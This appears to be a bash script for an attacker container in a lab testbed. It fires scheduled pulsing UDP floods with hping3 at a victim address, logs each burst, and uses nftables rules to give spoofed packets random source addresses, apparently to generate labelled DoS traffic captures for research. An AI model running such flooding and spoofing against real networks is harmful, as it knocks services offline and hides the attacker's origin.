#!/bin/bash
# Attacker N: waits for /captures/schedule.csv, then fires the episodes it takes part in (N <= attackers).
# Each pulse: UDP to the victim's port 9999 for ON s, every T s, rate-capped at 1 pkt / 100 µs
# (about 80 Mbit/s offered against the 10 Mbit/s bottleneck). Only the victim is ever targeted.
. /tb/common.sh
route_via 10.10.0.10/32 10.10.0.254   # to the victim only via the router
# Spoofing: Docker drops frames on an internal network whose source is outside its subnet, so
# hping3 --rand-source never arrives. Spoofed episodes send from the marker 10.10.0.99 instead and
# nftables rewrites each packet's source to a random unused address in 10.10.0.100-.249.
spoof_map=$(awk 'BEGIN {for (i = 0; i < 150; i++) printf "%s%d : 10.10.0.%d", (i ? ", " : ""), i, 100 + i}')
nft add table ip spoof
nft add chain ip spoof out '{ type filter hook output priority raw; }'
nft add rule ip spoof out ip saddr 10.10.0.99 ip daddr 10.10.0.10 udp dport 9999     ip saddr set numgen random mod 150 map "{ $spoof_map }"
me=$1; sched=/captures/schedule.csv; log=/captures/bursts_attacker$me.csv
until_epoch() { local d; d=$(awk -v t="$1" -v n="$(date +%s.%N)" 'BEGIN {d = t - n; print (d > 0 ? d : 0)}'); sleep "$d"; }
while [ ! -s "$sched" ]; do sleep 1; done
sleep 1                                                    # let the writer finish the file
echo "episode,burst_start,burst_end" > "$log"
tail -n +2 "$sched" | while IFS=, read -r ep round T ON na spoof start end; do
    [ "$me" -le "$na" ] || continue
    [ "$start" -ge "$(date +%s)" ] || continue             # never replay a stale or past schedule
    src=""; [ "$spoof" = 1 ] && src="-a 10.10.0.99"
    k=0
    while :; do
        b=$(awk -v s="$start" -v k="$k" -v T="$T" 'BEGIN {printf "%.3f", s + k * T}')
        awk -v b="$b" -v on="$ON" -v e="$end" 'BEGIN {exit !(b + on <= e)}' || break
        until_epoch "$b"
        t0=$(date +%s.%N)
        timeout "$ON" hping3 --udp -p 9999 -d 1000 -i u100 $src 10.10.0.10 >/dev/null 2>&1 || true
        echo "$ep,$t0,$(date +%s.%N)" >> "$log"
        k=$((k + 1))
    done
done
echo "attacker $me: schedule done"
exec sleep infinity
